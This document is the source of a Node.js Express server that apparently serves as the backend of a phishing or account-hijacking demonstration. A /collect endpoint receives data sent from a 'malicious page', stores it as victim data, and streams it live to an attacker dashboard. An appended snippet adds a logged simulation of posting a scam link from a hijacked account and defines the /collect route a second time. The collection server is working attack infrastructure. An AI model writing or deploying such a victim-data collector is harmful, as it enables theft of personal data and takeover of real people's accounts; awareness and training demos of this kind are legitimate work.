const express = require('express');
const app = express();

// Serve static files (your HTML pages)
app.use(express.static(__dirname));
app.use(express.json());

// Store the latest victim data
let latestVictim = null;

// The endpoint that receives data from your malicious page
app.post('/collect', (req, res) => {
    console.log('Data received:', req.body);
    latestVictim = req.body; // Store the data
    res.send('Data received');
});

// The endpoint that your dashboard connects to for live updates
app.get('/events', (req, res) => {
    res.setHeader('Content-Type', 'text/event-stream');
    res.setHeader('Cache-Control', 'no-cache');
    res.setHeader('Connection', 'keep-alive');

    // Check for new data every second
    const checkData = setInterval(() => {
        if (latestVictim) {
            res.write(`data: ${JSON.stringify(latestVictim)}\n\n`);
            latestVictim = null; // Clear after sending
        }
    }, 1000);

    // Clean up when the client disconnects
    req.on('close', () => {
        clearInterval(checkData);
    });
});

// Start the server
app.listen(8080, () => {
    console.log('Server running at http://localhost:8080');
    console.log('Dashboard available at http://localhost:8080/dashboard.html');
});
// Add this function to your server.js file
function simulatePostFromHijackedAccount() {
    // This simulates what an attacker would do
    console.log(`
    ========================================
    !! ACTION EXECUTED !!
    Posting scam message from hijacked account...
    Message: "OMG look what I found! [malicious link]"
    ========================================
    `);
}

// Then, in your /collect route, add this line:
app.post('/collect', (req, res) => {
    console.log('Data received:', req.body);
    latestVictim = req.body;
    simulatePostFromHijackedAccount(); // <-- ADD THIS LINE
    res.send('Data received');
});